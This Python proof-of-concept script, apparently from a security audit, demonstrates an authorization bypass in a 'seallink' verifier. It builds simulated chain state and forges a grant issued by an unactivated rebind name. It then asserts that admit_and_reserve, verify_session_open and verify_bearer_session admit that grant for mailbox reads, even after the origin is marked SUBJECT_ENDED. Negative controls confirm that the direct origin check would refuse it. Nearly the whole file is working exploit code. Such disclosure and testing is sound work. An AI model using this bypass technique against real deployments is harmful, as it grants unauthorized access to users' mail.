"""PoC 4: awaiting_activation == True AND SUBJECT_ENDED bypass in admit_and_reserve, verify_session_open,
and verify_bearer_session for matured 0x13 voluntary-rebind target B_2 prior to Step-3 activation.

Root cause:
  _verify_backing_grant_chain (tools/seallink_verifier.py:14779-14796) and
  _validate_session_backing_grant (tools/seallink_verifier.py:16247-16264) only check
  `origin_bundle.get("name_binding").get("registration") == iss_pin["registration"]` (ignoring
  voluntary_rebind_bindings[], recovery_bindings[], origin_bundles_by_oid, and wire bytes).
  Because B_2 is forbidden from carrying link.origin prior to Step-3 activation (hist_oid is None),
  both entrypoints SKIP verify_origin_and_status() completely and ADMIT grants issued by unactivated B_2
  — even when the origin is SUBJECT_ENDED!
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s2 import (
    DER_SIG_ALL,
    GENESIS_MAIN,
    add_confirmed_tx,
    add_name_lineage,
    append_name_update,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    sl,
    spend_input_for_policy,
    sv,
)


def _setup_matured_unactivated_0x13(with_subject_end: bool = False):
    tip_h = 749000
    env = build_autonomous_origin_env(
        tag="p4",
        tip_h=tip_h,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=False,
    )
    cv = env["cv"]
    oid = env["oid"]

    # Create host + B_2 (clean, NO link.origin yet — awaiting Step-3 activation!)
    k_host_o, k_host_r = kp("p4-host-o"), kp("p4-host-r")
    host_reg_tx = h32("p4-host-reg")
    add_name_lineage(cv, "id/p4-host", host_reg_tx, k_host_o["owner_pol"], {}, first_h=748050)
    host_pin = {"name": "id/p4-host", "owner_policy": k_host_o["owner_pol"], "registration": {"txid": host_reg_tx, "vout": 0}}

    k_b2, k_b2_g = kp("p4-b2-own"), kp("p4-b2-grant")
    b2_man = {
        "type": "seallink-manifest/1",
        "network": "main",
        "owner": "id/p4-b2",
        "seq": 1,
        "providers": [{"label": "work", "provider": host_pin, "service_type": "mail"}],
    }
    b2_man_h = sl.content_addr(b2_man)
    b2_reg_tx = h32("p4-b2-reg")
    b2_rec = add_name_lineage(
        cv,
        "id/p4-b2",
        b2_reg_tx,
        k_b2["owner_pol"],
        {"link": {"grant": k_b2_g["xpk"]}, "m": {"h": b2_man_h, "s": 1}},
        first_h=748150,
    )

    # Step 1: T_offer on B_2 at h=748200 creating consent_utxo at vout 1
    offer_tx = h32("p4-offer")
    prev_b2_u = b2_rec["updates"][-1]
    u_off = append_name_update(
        cv, b2_rec, "id/p4-b2", offer_tx, 748200, k_b2["owner_pol"],
        {"link": {"grant": k_b2_g["xpk"]}, "m": {"h": b2_man_h, "s": 1}},
    )
    add_confirmed_tx(
        cv, offer_tx, 748200,
        {
            "0": {"script_pubkey_hex": u_off["output_script_hex"], "value_sat": 1000000},
            "1": {"script_pubkey_hex": k_b2["spk_hex"], "value_sat": 546},
        },
        inputs=[{
            "prev_txid": prev_b2_u["txid"], "prev_vout": 0, "script_sig_hex": "",
            "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": prev_b2_u["output_script_hex"],
        }],
        version=0x7100,
    )

    # Step 2: T_rebind (82B 0x13) on B_1 at h=748210 (matures at 748354 < tip 749000!)
    b2_obj = {
        "type": "seallink-name-binding/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "origin_id": oid,
        "seq": 2,
        "binding_mode": "voluntary",
        "name": "id/p4-b2",
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": env["b1_id"],
        "consent_outpoint": {"txid": offer_tx, "vout": 1},
        "delay_blocks": 144,
    }
    b2_id = sl.object_id(b2_obj)
    opret_13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg_tx, b2_reg_vout=0, delay_blocks=144).hex()
    tx13_id = h32("p4-tx13")
    prev_b1_u = cv["names"]["id/p4-b1"]["updates"][-1]
    u13 = append_name_update(cv, cv["names"]["id/p4-b1"], "id/p4-b1", tx13_id, 748210, env["k_b1"]["owner_pol"], {}, opreturn_hex=opret_13)
    cv["txs"][offer_tx]["outputs"]["1"]["spent_by_txid"] = tx13_id
    add_confirmed_tx(
        cv, tx13_id, 748210,
        {"0": {"script_pubkey_hex": u13["output_script_hex"], "value_sat": 1000000}},
        inputs=[
            {
                "prev_txid": prev_b1_u["txid"], "prev_vout": 0, "script_sig_hex": "",
                "witness": [DER_SIG_ALL, env["k_b1"]["cpk"]], "prevout_script_pubkey_hex": prev_b1_u["output_script_hex"],
            },
            {
                "prev_txid": offer_tx, "prev_vout": 1, "script_sig_hex": "",
                "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": k_b2["spk_hex"],
            },
        ],
        opreturn_hex=opret_13,
        version=0x7100,
    )

    ob = copy.deepcopy(env["ob"])
    ob["voluntary_rebind_bindings"] = [b2_obj]

    if with_subject_end:
        end_env = sl.sign_envelope({
            "type": "seallink-end/1",
            "network": "main",
            "genesis": GENESIS_MAIN,
            "origin_id": oid,
            "issuer": env["iss_pin"],
            "status_prev_outpoint": {"txid": env["sseal_tx"], "vout": 0},
            "reason": "dematerialization",
            "basis_sha256": h32("p4-end-basis"),
            "issued_at": cv["now"] - 3600,
        }, [env["k_iss_cred"]["sk"]])
        end_tx = h32("p4-end-tx")
        cv["txs"][env["sseal_tx"]]["outputs"]["0"]["spent_by_txid"] = end_tx
        add_confirmed_tx(
            cv, end_tx, 748400,
            {"1": {"script_pubkey_hex": env["k_ss"]["spk_hex"], "value_sat": 1000}},
            inputs=[spend_input_for_policy(cv, env["sseal_tx"], 0, env["k_ss"]["owner_pol"])],
            opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(),
        )
        ob["end_record"] = end_env

    # Build a 100% schema-valid root grant & invocation issued by unactivated B_2!
    k_rcpt, k_seal = kp("p4-rcpt"), kp("p4-gseal")
    g_fund_tx, g_seal_tx, g_iss_tx = h32("p4-g-fund"), h32("p4-g-seal"), h32("p4-g-iss")
    b2_pin = {
        "name": "id/p4-b2",
        "owner_policy": k_b2["owner_pol"],
        "registration": {"txid": b2_reg_tx, "vout": 0},
        "role_policy": k_b2_g["role_pol"],
    }
    g_payload = {
        "type": "seallink-grant/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "issuer": b2_pin,
        "recipient": {"mode": "key", "key": k_rcpt["xpk"]},
        "executor": {"name": "id/p4-host", "key": k_host_r["xpk"]},
        "recent_block": bh(748990),
        "not_before_height": 748990,
        "not_after_height": 755000,
        "revocation": {
            "mode": "seal",
            "kind": "revocable",
            "construction": "W",
            "seal": {"txid": g_seal_tx, "vout": 0, "script_policy": k_seal["owner_pol"]},
        },
        "capabilities": [{
            "action": "mail/read",
            "target": "mailbox:id/p4-b2:work",
            "where": {"folder": {"eq": "Inbox"}},
        }],
    }
    g_env = sl.sign_envelope(g_payload, [k_b2_g["sk"]])
    gid = sl.object_id(g_payload)
    iss_dig = sl.signing_digest({"type": "seallink-issuance/1", "genesis": GENESIS_MAIN, "grant_id": gid, "grant_content_addr": sl.content_addr(g_env)}).hex()
    add_confirmed_tx(cv, g_fund_tx, 748980, {"0": {"script_pubkey_hex": k_b2["spk_hex"], "value_sat": 10000, "spent_by_txid": g_seal_tx}})
    add_confirmed_tx(
        cv, g_seal_tx, 748991,
        {
            "0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 546},
            "1": {"script_pubkey_hex": k_b2["spk_hex"], "value_sat": 546, "spent_by_txid": g_iss_tx},
        },
        inputs=[{"prev_txid": g_fund_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": k_b2["spk_hex"]}],
    )
    add_confirmed_tx(
        cv, g_iss_tx, 748992, {},
        inputs=[{"prev_txid": g_seal_tx, "prev_vout": 1, "script_sig_hex": "", "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": k_b2["spk_hex"]}],
        opreturn_hex=sl.encode_opreturn(0x01, iss_dig).hex(),
    )

    inv_env = sl.sign_envelope({
        "type": "seallink-invocation/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "action": "mail/read",
        "target": "mailbox:id/p4-b2:work",
        "arguments": {"folder": "Inbox", "message_id": "m1"},
        "executor": {"name": "id/p4-host", "key": k_host_r["xpk"]},
        "iat": cv["now"],
        "exp": cv["now"] + 300,
        "nonce": h32(f"p4-nonce-{with_subject_end}"),
        "proof_path": [{"grant_id": gid, "issuance_txid": g_iss_tx}],
    }, [k_rcpt["sk"]])

    ecfg = {
        "name": "id/p4-host",
        "key": k_host_r["xpk"],
        "pin": host_pin,
        "actions": ["mail/read"],
        "mailbox_bindings": {"mailbox:id/p4-b2:work": {"name": "id/p4-b2", "owner_policy": k_b2["owner_pol"], "registration": {"txid": b2_reg_tx, "vout": 0}}},
    }
    assert_chainview_schema_valid(cv)
    return env, cv, ob, g_env, gid, g_iss_tx, inv_env, b2_man, b2_man_h, ecfg, k_rcpt, k_b2, k_b2_g, k_host_r


def main():
    j_scope = ("main", GENESIS_MAIN)

    # --- CASE 1: Matured 0x13 B_2 with awaiting_activation == True ---
    env, cv, ob, g_env, gid, g_iss_tx, inv_env, b2_man, b2_man_h, ecfg, k_rcpt, k_b2, k_b2_g, k_host_r = _setup_matured_unactivated_0x13(with_subject_end=False)
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        trusted_origin_issuer_pins=env["v"].trusted_origin_issuer_pins,
        enabled_modules={"core", "bearer-sessions"},
        enforce_schemas=True,
        require_jsonschema=True,
    )

    # NEGATIVE CONTROL 1: Direct verify_origin_and_status properly REFUSES ORIGIN_BINDING_INVALID while awaiting_activation == True!
    assert v.verify_origin_and_status(ob, sv.ChainView(cv)) == (None, "ORIGIN_BINDING_INVALID")
    print("[NEGATIVE CONTROL 1 PASS] verify_origin_and_status refuses unactivated B_2: ORIGIN_BINDING_INVALID")

    # POSITIVE EXPLOIT 1A: admit_and_reserve ADMITS unactivated B_2 grant despite origin_bundle explicitly presented!
    j1 = sv.FencedJournal(h32("p4-j1"), chain_scope=j_scope)
    bundle = {"grants": [g_env], "manifests": {b2_man_h: b2_man}, "origin_bundle": ob, "origin_bundles_by_oid": {env["oid"]: ob}}
    res_adm = v.admit_and_reserve(inv_env, bundle, sv.ChainView(cv), j1, ecfg, actual_message_meta={"folder": "Inbox"})
    assert res_adm.verdict == "ADMIT", f"Expected bypass ADMIT, got {res_adm}"
    print(f"[POSITIVE EXPLOIT 1A CONFIRMED] admit_and_reserve ADMITS grant from unactivated 0x13 B_2 (awaiting_activation=True): verdict={res_adm.verdict}")

    # POSITIVE EXPLOIT 1B: verify_session_open + verify_bearer_session ALSO ADMIT unactivated B_2!
    j2 = sv.FencedJournal(h32("p4-j2"), chain_scope=j_scope)
    sess_id = h32("p4-sess")
    slot_b = h32("p4-slotb")
    open_env = sl.sign_envelope({
        "type": "seallink-session-open/1",
        "network": "main",
        "genesis": GENESIS_MAIN,
        "op": "open",
        "slot_binding": slot_b,
        "quotas": [],
        "executor": {"name": "id/p4-host", "key": k_host_r["xpk"]},
        "iat": cv["now"],
        "exp": cv["now"] + 600,
        "nonce": h32("p4-sopen-nonce"),
        "proof_path": [{"grant_id": gid, "issuance_txid": g_iss_tx}],
    }, [k_rcpt["sk"]])
    tok = h32("p4-bearer-tok")
    res_so = v.verify_session_open(open_env, bundle, sv.ChainView(cv), j2, ecfg, bearer_token=tok)
    assert res_so.verdict == "ADMIT", f"Expected session_open bypass ADMIT, got {res_so}"
    res_bs = v.verify_bearer_session(
        tok, slot_b, sv.ChainView(cv), j2,
        grant_env=g_env, origin_bundle=ob, origin_bundles_by_oid={env["oid"]: ob},
        presented_manifests={b2_man_h: b2_man},
        action="mail/read", target="mailbox:id/p4-b2:work",
        arguments={"folder": "Inbox", "message_id": "m1"},
        actual_message_meta={"folder": "Inbox"}, executor_cfg=ecfg,
    )
    assert res_bs.verdict == "ADMIT", f"Expected bearer_session bypass ADMIT, got {res_bs}"
    print(f"[POSITIVE EXPLOIT 1B CONFIRMED] verify_session_open & verify_bearer_session BOTH ADMIT unactivated B_2: open={res_so.verdict}, bearer={res_bs.verdict}")

    # --- CASE 2: Matured unactivated 0x13 B_2 whose origin is SUBJECT_ENDED (status_seal spent by seallink-end/1)! ---
    env2, cv2, ob2, g_env2, gid2, g_iss_tx2, inv_env2, b2_man2, b2_man_h2, ecfg2, _, k_b2_2, k_b2_g2, _ = _setup_matured_unactivated_0x13(with_subject_end=True)
    assert v.verify_origin_and_status(ob2, sv.ChainView(cv2)) == (None, "SUBJECT_ENDED")
    print("[NEGATIVE CONTROL 2 PASS] verify_origin_and_status refuses ended origin: SUBJECT_ENDED")

    j3 = sv.FencedJournal(h32("p4-j3"), chain_scope=j_scope)
    bundle2 = {"grants": [g_env2], "manifests": {b2_man_h2: b2_man2}, "origin_bundle": ob2, "origin_bundles_by_oid": {env2["oid"]: ob2}}
    res_end = v.admit_and_reserve(inv_env2, bundle2, sv.ChainView(cv2), j3, ecfg2, actual_message_meta={"folder": "Inbox"})
    assert res_end.verdict == "ADMIT", f"Expected SUBJECT_ENDED bypass ADMIT, got {res_end}"
    print(f"[POSITIVE EXPLOIT 2 CONFIRMED] admit_and_reserve ADMITS grant from SUBJECT_ENDED origin on unactivated B_2: verdict={res_end.verdict}")

    # NEGATIVE CONTROL 3: Once B_2 writes link.origin (Step-3 activated), admit_and_reserve DOES catch SUBJECT_ENDED!
    cv2_act = copy.deepcopy(cv2)
    append_name_update(
        cv2_act, cv2_act["names"]["id/p4-b2"], "id/p4-b2", h32("p4-b2-s3"), 748500,
        k_b2_2["owner_pol"], {"link": {"origin": env2["oid"], "grant": k_b2_g2["xpk"]}, "m": {"h": b2_man_h2, "s": 1}},
    )
    assert_chainview_schema_valid(cv2_act)
    j4 = sv.FencedJournal(h32("p4-j4"), chain_scope=j_scope)
    res_neg3 = v.admit_and_reserve(inv_env2, bundle2, sv.ChainView(cv2_act), j4, ecfg2, actual_message_meta={"folder": "Inbox"})
    assert res_neg3.verdict == "REFUSE" and res_neg3.refusal_code == "SUBJECT_ENDED", f"Neg3 failed: {res_neg3}"
    print(f"[NEGATIVE CONTROL 3 PASS] Once B_2 writes link.origin, admit_and_reserve refuses SUBJECT_ENDED: {res_neg3}")
    print("ALL POC_04 ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
